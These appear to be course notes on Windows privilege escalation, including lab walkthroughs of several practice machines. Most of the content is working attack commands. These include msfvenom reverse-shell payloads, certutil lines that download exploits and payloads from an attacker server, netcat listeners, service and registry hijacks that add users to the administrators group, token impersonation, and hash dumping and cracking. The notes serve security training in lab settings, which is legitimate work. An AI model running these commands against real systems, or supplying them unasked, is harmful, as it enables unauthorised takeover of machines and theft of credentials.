# Windows Privilege Escalation for Beginners

**Notes for the Windows Privilege Escalation for Beginners Course:**

## Topics:

1. [Initial Enumeration and Automated Tools](#Initial-Enumeration-and-Automated-Tools)
2. [Escalation Paths](#Escalation-Paths)
3. [Capstone Challenge](#Capstone-Challenge)

Resources:

* [Fuzzy Security Guide](https://fuzzysecurity.com/tutorials/16.html)
* [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
* [absolomb's Guide](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
* [sushant747's Guide](https://sushant747.gitbooks.io/total-oscp-guide/content/privilege_escalation_windows.html)
* [Windows Privesc Checklist](https://book.hacktricks.xyz/windows-hardening/checklist-windows-privilege-escalation)

<br>

## Initial Enumeration and Automated Tools

1. [System Enumeration](#system-enumeration)
2. [User Enumeration](#user-enumeration)
3. [Network Enumeration](#network-enumeration)
4. [Password Hunting](#password-hunting)
5. [AV Enumeration](#av-enumeration)
6. [Automated Enumeration Tools](#automated-enumeration-tools)

### System Enumeration

* This is the stage where we have a reverse shell, and we need to enumerate the complete system for clues.

```shell
#from Meterpreter shell to Windows cmd
shell

systeminfo

#extract particular info
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

hostname

wmic qfe
#check patches

wmic qfe get Caption,Description,HotFixID,InstalledOn
#filters info

wmic logicaldisk get caption,description,providername
#list drives
```

### User Enumeration

```shell
#in windows cmd
whoami

whoami /priv
#privileges
#certain privileges can be enabled and misused

whoami /groups
#check for administrative groups

net user
#users on machine

net user babis
#get info about user

net localgroup

net localgroup administrators
```

### Network Enumeration

```shell
ipconfig

ipconfig /all

arp -a
#check arp tables

route print
#check routing tables

netstat -ano
#check listening ports
```

### Password Hunting

```shell
findstr /si password *.txt *.config *.ini
#find the word 'password' in txt files in particular directory
#we can use PayloadAllTheThings payloads for password hunting
```

### AV Enumeration

```shell
sc query windefend
#service control
#check windows defender

sc queryex type= service
#show all services
#check for AVs

netsh advfirewall firewall dump
#firewall enum
netsh firewall show state

netsh firewall show config
```

### Automated Enumeration Tools

* Executables:

  * [winPEAS.exe](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS)
  * [Seatbelt.exe](https://github.com/GhostPack/Seatbelt) (compile)
  * [Watson.exe](https://github.com/rasta-mouse/Watson) (compile)
  * [SharpUp.exe](https://github.com/GhostPack/SharpUp) (compile)

* PowerShell

  * [Sherlock.ps1](https://github.com/rasta-mouse/Sherlock)
  * [PowerUp.ps1](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)
  * [jaws-enum.ps1](https://github.com/411Hall/JAWS)

* Others:

  * [windows-exploit-suggester.py](https://github.com/AonCyberLabs/Windows-Exploit-Suggester) (run locally)
  * [Exploit Suggester](https://www.rapid7.com/blog/post/2015/08/11/metasploit-local-exploit-suggester-do-less-get-more/) (Metasploit)

```shell
#exploring enumeration tools when we cannot upload executables or files

#in Meterpreter shell
#exploit suggester
run post/multi/recon/local_exploit_suggester

#shell
shell

systeminfo
#copy sysinfo to a file sysinfo.txt

#in attacker machine
#update windows-exploit-suggester
python2 windows-exploit-suggester.py --update
#note database .xls file

pip2 install --user xlrd==1.1.0

python2 windows-exploit-suggester.py --database 2022-10-27-mssb.xls --systeminfo samplesysinfo.txt
#this gives us vulnerabilities list
```

<br>

## Escalation Paths

1. [Kernel Exploits](#kernel-exploits)
2. [Passwords and Port Forwarding](#passwords-and-port-forwarding)
3. [Windows Subsystem for Linux](#windows-subsystem-for-linux)
4. [Impersonation and Potato Attacks](#impersonation-and-potato-attacks)
5. [getsystem](#getsystem)
6. [runas](#runas)
7. [Registry](#registry)
8. [Executable Files](#executable-files)
9. [Startup Applications](#startup-applications)
10. [Service Permissions](#service-permissions)

### Kernel Exploits

* [Reference for Windows Kernel exploits](https://github.com/SecWiki/windows-kernel-exploits)

```shell
#metasploit kernel exploitation
#exploit suggested by exploit suggester
use exploit/windows/local/ms10_015_kitrap0d

options

set SESSION 9

set LHOST tun0

set LPORT 5555
#gives meterpreter shell
getuid
```

```shell
#manual kernel exploitation
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f aspx > manual.aspx
#create aspx shell

ftp 10.10.10.5
#anonymous login

put manual.aspx

exit

nc -lvnp 4444
#setup listener
#check uploaded aspx shell on web
#we get a reverse shell

whoami
#iis apppool\web

#in attacker machine
#check for vulnerable kernel exploits using windows exploit suggester
#and download exploit files for MS10-059
python3 -m http.server

#in victim shell
cd C:\Windows\Temp

certutil -urlcache -f http://10.10.14.5:8000/ms10-059.exe ms.exe

#setup listener on attacker machine
nc -nvlp 5555

#in victim shell
ms.exe 10.10.14.5 5555

#we get reverse shell on port 5555 listener
whoami
#system
```

### Passwords and Port Forwarding

```shell
systeminfo

whoami

net users

net user alfred
#check groups

ipconfig

netstat -ano
#check open ports

arp -a

#hunting for cleartext passwords
findstr /si password *.txt

#search in registry
reg query HKLM /f password /t REG_SZ /s
#preferred method

reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon"

#attempt in case of password reuse
#we can use port forwarding method using plink.exe

#in attacker machine
python3 -m http.server

#in victim machine
cd C:\Users\alfred

certutil -urlcache -f http://10.10.14.2:8000/plink.exe plink.exe

#in attacker machine
#for plink config
sudo apt install ssh

sudo gedit /etc/ssh.sshd_config
#edit to enable permitrootlogin

sudo service ssh restart
sudo service ssh start

#in victim machine
plink.exe -l root -pw passwordHere -R 445:127.0.0.1:445 10.10.14.2
#access port 445 of victim machine from port 445 of attacker machine

#we get attacker shell in victim session
winexe -U Administrator%Welcome1! //127.0.0.1 "cmd.exe"
#winexe to run Windows commands on Linux
#127.0.0.1 as we are using port forwarding
#password reuse

whoami
#Administrator
```

### Windows Subsystem for Linux

```shell
#on windows shell
where -R C:\Windows bash.exe

where -R C:\Windows wsl.exe
#to find bash.exe or wsl.exe
#for getting into wsl

C:\Windows\WinSxS\amd64_microsoft-windows-lxss-wsl_31bf3856ad364e35_10.0.17134.1_none_686f10b5380a84cf\bash.exe
#we get linux shell now

whoami
#root

#we cannot access the Windows files yet

python -c "import pty;pty.spawn('/bin/bash')"

#using linux privesc

ls -la
#check files

history
#check history
#this contains creds for Administrator

#on attacker machine
smbexec.py Administrator:'passwordfound'@10.10.10.97
#gives us a semi-shell as System
```

### Impersonation and Potato Attacks

* Tokens - temporary keys that allow access to system/network without using creds.

* Types of tokens:

  * Delegate - logging into machine, using RDP

  * Impersonate - 'non-interactive', like attaching network drive or domain logon script

* Token impersonation - impersonate another user logged onto system.

* Certain enabled privileges, which can be found out by ```whoami /priv```, can be [impersonation privileges](https://github.com/gtworek/Priv2Admin).

* An example of a Potato attack would be [Juicy Potato](https://github.com/ohpe/juicy-potato), which exploits the enabled ```SeImpersonate``` or ```SeAssignPrimaryToken``` privileges:

```shell
whoami /priv
#SeImpersonatePrivilege enabled

#in attacker machine
msfconsole -q

use exploit/multi/script/web_delivery

options

show targets

set target 2
#powershell

set payload windows/meterpreter/reverse_tcp
#x64 does not work

set LHOST 10.10.14.3

set srvhost 10.10.14.3

run
#this gives us a powershell command to run
#run the command in victim shell
#we get a meterpreter shell

sessions 1

getuid
#kohsuke
#now we can try potato exploit

background

use exploit/windows/local/ms16_075_reflection

options

set LHOST 10.10.14.3

set LPORT 5555

set payload windows/x64/meterpreter/reverse_tcp

load incognito

list_tokens -u
#we have impersonate token

impersonate_token "NT AUTHORITY\SYSTEM"

shell
#we get shell as System
```

### getsystem

```shell
#in meterpreter shell
getsystem
#uses multiple techniques for privesc
#can be detected by antivirus

getsystem -h
```

### runas

```shell
cmdkey /list
#there are stored creds for Administrator

#we can use runas to get root flag
C:\Windows\System32\runas.exe /user:ACCESS\Administrator /savecred "C:\Windows\System32\cmd.exe /c TYPE C:\Users\Administrator\Desktop\root.txt > C:\Users\security\Desktop\root.txt"
```

### Registry

```shell
#check autoruns in victim machine
#in cmd prompt
C:\Users\User\Desktop\Tools\Autoruns\Autoruns64.exe

#for 'My Program' entry in Autoruns
#check access using accesschk tool
C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\Autorun Program"
#'Everyone' user group has all access permission on 'program.exe'

#in attacker machine
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.14.31.212 -f exe -o program.exe

msfconsole -q

use multi/handler

set payload windows/meterpreter/reverse_tcp

set LHOST 10.14.31.212

run
#starts listener

#in another tab
python3 -m http.server

#in attacker machine
certutil.exe -urlcache -f http://10.14.31.212:8000/program.exe program.exe

copy program.exe "C:\Program Files\Autorun Program"
#overwrites autorun program.exe with malicious program

#now we can logout and login back as administrator user
#this gives us a meterpreter shell at our msfconsole listener
```

```shell
#AlwaysInstallElevated
#in victim cmd prompt
reg query HKLM\Software\Policies\Microsoft\Windows\Installer

reg query HKCU\Software\Policies\Microsoft\Windows\Installer
#for both queries, AlwaysInstallElevated is 1

#in attacker machine
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.14.31.212 -f msi -o setup.msi

msfconsole -q

set payload windows/meterpreter/reverse_tcp

set LHOST 10.14.31.212

run

#in victim machine
cd C:\Temp

certutil.exe -urlcache -f http://10.14.31.212:8000/setup.msi setup.msi

msiexec /quiet /qn /i C:\Temp\setup.msi

net local administrators
#our user is added to Administrators group
```

```shell
#regsvc
#in victim powershell
Get-Acl -Path hklm:\System\CurrentControlSet\services\regsvc | fl
#output shows that user belongs to 'Interactive' and has 'full control' over registry key

#copy the required source file, windows_service.c to attacker machine

#in attacker machine
vim windows_service.c
#replace system() function code to include -
#cmd.exe /k net localgroup administrators user /add

#compile the C code
x86_64-w64-mingw32-gcc windows_service.c -o x.exe

#copy x.exe to victim machine in C:\Temp
#in victim command prompt
reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d C:\Temp\x.exe /f
#add registry entry with image path value as x.exe

sc start regsvc
#start modified service

net localgroup administrators
#our user is added to administrators group
```

### Executable Files

```shell
#in victim cmd prompt
C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\File Permissions Service"
#'everyone' user group has all access permission on filepermservice.exe

#similar to regsvc
#create and upload malicious exe to C:\Temp
copy /y C:\Temp\x.exe "C:\Program Files\File Permissions Service\filepermservice.exe"

sc start filepermsvc

net localgroup administrators
#our user is added to admin group
```

### Startup Applications

```shell
#in windows cmd prompt
icacls.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
#BUILTIN\Users group has full access (F) to directory

#in attacker machine
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.14.31.212 -f exe -o x.exe

msfconsole -q

use multi/handler

set payload windows/meterpreter/reverse_tcp

set LHOST 10.14.31.212

run

#now copy x.exe to windows machine
move x.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"

#logout and then login as administrator
#we get a meterpreter shell now
```

### Service Permissions

```shell
#binary paths
#in windows cmd
C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wuvc daclsvc
#user has SERVICE_CHANGE_CONFIG permission

sc qc daclsvc

sc config daclsvc binpath= "net localgroup administrators user /add"

sc start daclsvc

net localgroup administrators
#it works and user has been added to the group

#we can also exploit unquoted service paths, if any exist
```

<br>

## Capstone Challenge

1. [Arctic](#arctic)
2. [Bastard](#bastard)
3. [Alfred](#alfred)
4. [Bastion](#bastion)
5. [Querier](#querier)

### Arctic

* Open ports & services includes fmtp on port 8500.

* Checking the webpage on port 8500 leads us to two directories - /CFIDE and /cfdocs

* There is a login page for Adobe ColdFusion 8 on /CFIDE/administrator; we can check for vulnerabilities.

* We can use any of the multiple exploits on Google to get the password (via directory traversal) and eventually, reverse shell.

* We get reverse shell as 'tolis'; we can use windows-exploit-suggester tool to check for possible exploits in order to escalate privileges.

* MS10-059 (Chimichurri) is shown as a possible exploit, and when we run the exploit, we get root.

### Bastard

* There is a webpage on port 80 which uses Drupal CMS, version 7.

* We can search for exploits for this version; we can get RCE exploits based on CVE-2018-7600.

* Using this exploit, we can get a shell as 'iusr'.

* We can use any tool such as Sherlock or PowerUp or windows-exploit-suggester to check for exploits.

* We get a possible exploit MS15-051; we can Google for the exploit files.

* Running the exploit accordingly will give us shell as system.

### Alfred

* There are webpages on both port 80 and 8080.

* Inspecting the webpages does not show anything significant; however there is a login page at port 8080.

* We can log into using admin:admin, and this leads to the Jenkins Dashboard.

* We can get a reverse shell from this dashboard by going to Build History > project > Configure > Execute Windows batch command.

* Here, we can run the powershell reverse-shell command, setup a listener and server on attacker machine.

* After saving the project, we need to select 'Build Now'.

* This gives us a reverse shell on our listener as bruce.

* Checking privileges, we can see that it has SeImpersonatePrivilege enabled.

* We can migrate to meterpreter by creating a ```windows/x64/meterpreter/reverse_tcp``` payload using msfvenom, setup 'multi/handler' listener on msfconsole, and download & execute the payload on our reverse shell.

* This gives us the Meterpreter shell.

* Using ```load incognito```, we can use the incognito module.

* ```list_tokens -u``` shows that we have the SYSTEM token available.

* ```impersonate_token "NT AUTHORITY\SYSTEM"``` helps us in privesc.

* We can later ```migrate``` to any other process if the shell is unstable.

### Bastion

* We can start by enumerating the SMB shares using ```smbclient``` tool.

* There is a Backups share which can be accessed, and it includes backups in the form of .vhd files.

* We can go through the main .vhd file by [mounting it on our Kali machine through remote share](https://medium.com/@klockw3rk/mounting-vhd-file-on-kali-linux-through-remote-share-f2f9542c1f25); this would use the ```guestmount``` tool.

* Once we complete mounting, we can go through the .vhd file as if we are in the Windows file system.

* Next, we can [extract the local SAM database from the file system](https://infinitelogins.com/2020/12/11/how-to-mount-extract-password-hashes-vhd-files/).

* We can use ```impacket-secretsdump``` to dump the extracted SAM database; this gives us a few hashes.

* We can crack one of the hashes, which gives us the password for the user 'L4mpje'.

* Using these creds, we can log into the machine via SSH.

* We have to enumerate now; using automated tools do not help a lot.

* We can go through the installed programs in ```C:\Program Files``` and ```C:\Program Files (x86)```.

* This shows that there is a program called mRemoteNG; we can look for exploits on Google.

* By searching, we can see that mRemoteNG stores passwords in a certain location, and they can be cracked using a mRemoteNG decryptor script from GitHub.

* By doing this, we get the password for Administrator, and we can login as admin now.

### Querier

* We can start by enumerating the SMB shares using ```smbclient``` - this includes a Reports share.

* This contains a .xlsm file; we can move it to our machine.

* We can extract the info from the file by using ```binwalk```; this contains multiple folders and files.

* By manual enumeration, we have a file inside the xl folder, vbaProject.bin

* This .bin file contains creds, it can be viewed using ```strings```.

* Now, we have the password for user 'reporting'; we can use ```mssqlclient.py``` to try to connect to the MSSQL service, with the windows-auth flag.

* We do not have enough privileges to use ```enable_xp_cmdshell```; so we can attempt to enumerate the tables, but it does not contain anything useful.

* We can attempt to [capture MSSQL creds with the help of ```responder```](https://medium.com/@markmotig/how-to-capture-mssql-credentials-with-xp-dirtree-smbserver-py-5c29d852f478)

* Using ```xp_dirtree``` in the mssql client, we manage to capture NTLMv2 hashes on ```responder```.

* We can crack the NTLMv2 hash using ```hashcat```; this gives us the password for the user 'mssql-svc'.

* With the password for 'mssql-svc', we can log into the MSSQL service again using ```mssqlclient.py```.

* This time, as we have more privileges, we can run ```enable_xp_cmdshell``` and then ```xp_cmdshell whoami``` - this works.

* To get a reverse shell, we can upload ```nc.exe``` from attacker machine using Python server; we can download the nc binary using ```xp_cmdshell``` and Powershell IWR command.

* After setting up listener on attacker machine, and then executing the netcat command for connection, we get a shell - we have received reverse shell from ```mssqlclient.py```

* We can use ```PowerUp.ps1``` for basic enumeration of the machine; transfer it to the victim machine.

* Using ```Invoke-AllChecks```, we can go through the findings.

* The output includes cached GPP files - this includes the password for Administrator.

* We can use these creds to log into as Administrator using ```evil-winrm``` and get root flag.
















